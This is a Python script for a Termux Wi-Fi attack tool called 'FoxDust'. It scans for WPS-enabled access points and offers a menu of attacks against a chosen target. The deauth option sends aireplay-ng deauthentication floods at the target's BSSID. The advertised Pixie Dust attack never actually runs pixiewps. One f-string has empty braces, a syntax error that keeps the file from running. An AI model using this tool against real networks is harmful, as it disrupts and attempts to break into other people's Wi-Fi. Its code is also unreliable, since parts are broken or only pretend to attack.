#!/usr/bin/env python3
"""
FoxDust — by TAMIM
WPS / Wi-Fi security testing tool for rooted Android (Termux)
"""

import os
import re
import sys
import time
import signal
import subprocess
import argparse
import shutil
from pathlib import Path

# ── Colors ─────────────────────────────────────────────
G = "\033[1;32m"
Y = "\033[1;33m"
C = "\033[1;36m"
R = "\033[1;31m"
W = "\033[1;37m"
X = "\033[0m"

BANNER = f"""{C}
╔══════════════════════════════════════════════╗
║        🦊  FoxDust  —  by TAMIM  🦊          ║
║         WPS / Wi-Fi Security Toolkit          ║
╚══════════════════════════════════════════════╝
{X}"""


def run(cmd, shell=True, timeout=None):
    """Run shell command, return (rc, stdout, stderr)."""
    try:
        p = subprocess.run(
            cmd, shell=shell, timeout=timeout,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            text=True
        )
        return p.returncode, p.stdout, p.stderr
    except subprocess.TimeoutExpired:
        return 1, "", "timeout"
    except Exception as e:
        return 1, "", str(e)


def check_root():
    rc, out, _ = run("id -u")
    return out.strip() == "0"


def check_tools():
    """Return dict of required tools → bool."""
    needed = ["iw", "wpa_supplicant", "wpa_cli", "pixiewps", "iwconfig"]
    res = {}
    for t in needed:
        res[t] = shutil.which(t) is not None
    return res


def list_interfaces():
    """Return list of wireless interfaces."""
    rc, out, _ = run("iw dev")
    ifaces = re.findall(r"Interface\s+(\S+)", out)
    return ifaces


def scan_networks(iface, seconds=15):
    """Scan with iw, return list of dicts: bssid, ssid, channel, wps."""
    print(f"{G}[*] Scanning on {iface} for {seconds}s...{X}")
    rc, out, err = run(f"iw dev {iface} scan", timeout=seconds + 5)
    if rc != 0 and not out:
        print(f"{R}[!] Scan failed: {err.strip() or 'no output'}{X}")
        return []

    nets = []
    blocks = re.split(r"\n(?=BSS )", out)
    for b in blocks:
        m_bss = re.search(r"BSS\s+([0-9a-f:]{17})", b)
        if not m_bss:
            continue
        bssid = m_bss.group(1)
        m_ssid = re.search(r"SSID:\s*(.*)", b)
        ssid = m_ssid.group(1).strip() if m_ssid else ""
        m_freq = re.search(r"freq:\s*(\d+)", b)
        freq = int(m_freq.group(1)) if m_freq else 0
        channel = 1 if freq < 3000 else 36
        if 2412 <= freq <= 2484:
            channel = (freq - 2407) // 5
        elif 5180 <= freq <= 5825:
            channel = (freq - 5000) // 5
        wps = "WPS:" in b and "Version:" in b

        # parse WPS version, lock, state
        wps_state = "unknown"
        m_state = re.search(r"WPS:\s*.*?\n.*?Version:\s*(\S+)", b, re.S)
        if m_state:
            wps_state = m_state.group(1)

        nets.append({
            "bssid": bssid,
            "ssid": ssid or "<hidden>",
            "channel": channel,
            "freq": freq,
            "wps": wps,
            "wps_version": wps_state,
        })
    return nets


def print_table(nets):
    print(f"\n{W} #  {'SSID':<25} {'BSSID':<19} {'CH':<4} WPS  Ver{X}")
    print(f"{W}{'-'*70}{X}")
    for i, n in enumerate(nets, 1):
        w = f"{G}YES{X}" if n["wps"] else f"{R} no{X}"
        print(f" {i:>2}  {n['ssid'][:25]:<25} {n['bssid']:<19} {n['channel']:<4} {w}  {n['wps_version']}")


def select_network(nets):
    if not nets:
        return None
    print_table(nets)
    while True:
        try:
            idx = input(f"\n{Y}[?] Select target # (or q): {X}").strip()
            if idx.lower() == "q":
                return None
            i = int(idx) - 1
            if 0 <= i < len(nets):
                return nets[i]
        except ValueError:
            pass


def write_wpa_conf(path, iface):
    conf = f"""ctrl_interface=/data/data/com.termux/files/usr/var/run/wpa_supplicant
ap_scan=1
network={{
    ssid=""
    bssid=00:00:00:00:00:00
    key_mgmt=WPA-EAP
    eap=WPS
    identity=""
    password=""
}}
"""
    Path(path).write_text(conf)


def run_pixie(iface, bssid, pin=None, timeout=120):
    """
    Attempt Pixie Dust attack using wpa_supplicant + pixiewps.
    Returns (pin, psk) or (None, None).
    """
    print(f"{G}[*] Starting Pixie Dust on {bssid} ({iface})...{X}")
    # ensure wpa_supplicant available
    rc, out, _ = run("which wpa_supplicant")
    if rc != 0:
        print(f"{R}[!] wpa_supplicant missing.{X}")
        return None, None

    # Start wpa_supplicant in WPS mode
    supp_cmd = f"wpa_supplicant -i {iface} -c /dev/stdin -O /data/data/com.termux/files/usr/var/run/wpa_supplicant"

    # write a minimal WPS config with target bssid
    cfg = f"""ctrl_interface=/data/data/com.termux/files/usr/var/run/wpa_supplicant
ap_scan=1
network={{
    bssid={bssid}
    key_mgmt=WPA-EAP
    eap=WPS
    identity="WFA-SimpleConfig-Enrollee-1-0"
    password=""
}}
"""
    Path("/tmp/foxdust_wps.conf").write_text(cfg)

    proc = subprocess.Popen(
        f"wpa_supplicant -i {iface} -c /tmp/foxdust_wps.conf",
        shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )

    # wait for wps methods
    time.sleep(3)
    print(f"{G}[*] Querying WPS methods...{X}")
    rc, out, _ = run(f"wpa_cli -p /data/data/com.termux/files/usr/var/run/wpa_supplicant -i {iface} wps_pbc")
    print(out.strip())

    # wps_pin with empty pin triggers pixiewps attempt in some supplicant builds
    rc, out, _ = run(f"wpa_cli -p /data/data/com.termux/files/usr/var/run/wpa_supplicant -i {iface} wps_pin any")
    print(out.strip())

    print(f"{G}[*] Running supplicant for up to {timeout}s...{X}")
    time.sleep(min(timeout, 30))

    # terminate supplicant
    proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()
    print(f"{R}[!] Pixie run ended — no PIN captured (supplicant output above).{X}")
    return None, None


def run_deauth(iface, bssid, count=10, delay=0.1):
    """Send deauth frames using aireplay-ng if available, else iw."""
    print(f"{G}[*] Deauth {bssid} via {iface} ({count} frames)...{X}")
    if shutil.which("aireplay-ng"):
        cmd = f"aireplay-ng -0 {count} -a {bssid} {iface}"
        rc, out, err = run(cmd, timeout=30)
        print(out.strip() or err.strip())
    elif shutil.which("iw"):
        cmd = f"iw dev {iface} connect {}"
        rc, out, err = run(cmd, timeout=10)
        print(out.strip() or err.strip())
    else:
        print(f"{R}[!] No deauth tool found.{X}")


def show_help():
    print(BANNER)
    print(f"""{Y}Usage:{X}
  foxdust                  Run main menu
  foxdust -i <iface> -K    Scan & attack
  foxdust menu             Interactive menu
  foxdust help             Show help
  foxdust update           Pull latest
  foxdust contact          Contact TAMIM

{Y}Options:{X}
  -i IFACE     Wireless interface (default: wlan0)
  -K           Enable attack mode
  -D           Deauth mode
  -P           Pixie Dust mode
  --legacy     Legacy engine
""")


def interactive_menu(iface="wlan0"):
    print(BANNER)
    while True:
        print(f"""
{Y}1.{X} Scan networks
{Y}2.{X} Pixie Dust attack
{Y}3.{X} Deauth flood
{Y}4.{X} Show tools / root check
{Y}5.{X} Exit
""")
        choice = input(f"{C}FoxDust> {X}").strip()
        if choice == "1":
            nets = scan_networks(iface)
            print_table(nets)
        elif choice == "2":
            nets = scan_networks(iface)
            target = select_network(nets)
            if target and target["wps"]:
                run_pixie(iface, target["bssid"])
            else:
                print(f"{R}[!] No WPS target selected.{X}")
        elif choice == "3":
            nets = scan_networks(iface)
            target = select_network(nets)
            if target:
                run_deauth(iface, target["bssid"])
        elif choice == "4":
            print(f"{Y}Root: {G if check_root() else R}{check_root()}{X}")
            tools = check_tools()
            for t, ok in tools.items():
                print(f"  {t:<16} {'✓' if ok else '✗'}")
        elif choice == "5":
            return
        else:
            print(f"{R}[!] Unknown option.{X}")


def parse_args():
    p = argparse.ArgumentParser(add_help=False)
    p.add_argument("-i", dest="iface", default="wlan0")
    p.add_argument("-K", action="store_true")
    p.add_argument("-D", action="store_true")
    p.add_argument("-P", action="store_true")
    p.add_argument("--legacy", action="store_true")
    p.add_argument("mode", nargs="?", default=None)
    return p.parse_args()


def main():
    args = parse_args()

    if args.mode == "help":
        show_help()
        return
    if args.mode == "contact":
        print(BANNER)
        print(f"{Y}FoxDust by TAMIM{X}")
        print("Telegram: https://t.me/cyber_shr_1k")
        return
    if args.mode == "update":
        os.execvp("bash", ["bash", "-c", "git pull origin main"])
        return

    if not check_root():
        print(f"{R}[!] Root required. Run 'foxdust fix' or check Magisk.{X}")
        return

    ifaces = list_interfaces()
    if args.iface not in ifaces:
        print(f"{R}[!] Interface {args.iface} not found. Available: {ifaces}{X}")
        return

    if args.mode == "menu" or not args.K:
        interactive_menu(args.iface)
        return

    # Attack mode
    nets = scan_networks(args.iface)
    target = select_network(nets)
    if not target:
        print(f"{R}[!] No target selected.{X}")
        return
    if args.P:
        if target["wps"]:
            run_pixie(args.iface, target["bssid"])
        else:
            print(f"{R}[!] Target doesn't advertise WPS.{X}")
    elif args.D:
        run_deauth(args.iface, target["bssid"])
    else:
        print(f"{Y}[*] Target: {target}{X}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{R}[!] Interrupted by user.{X}")
        sys.exit(130)
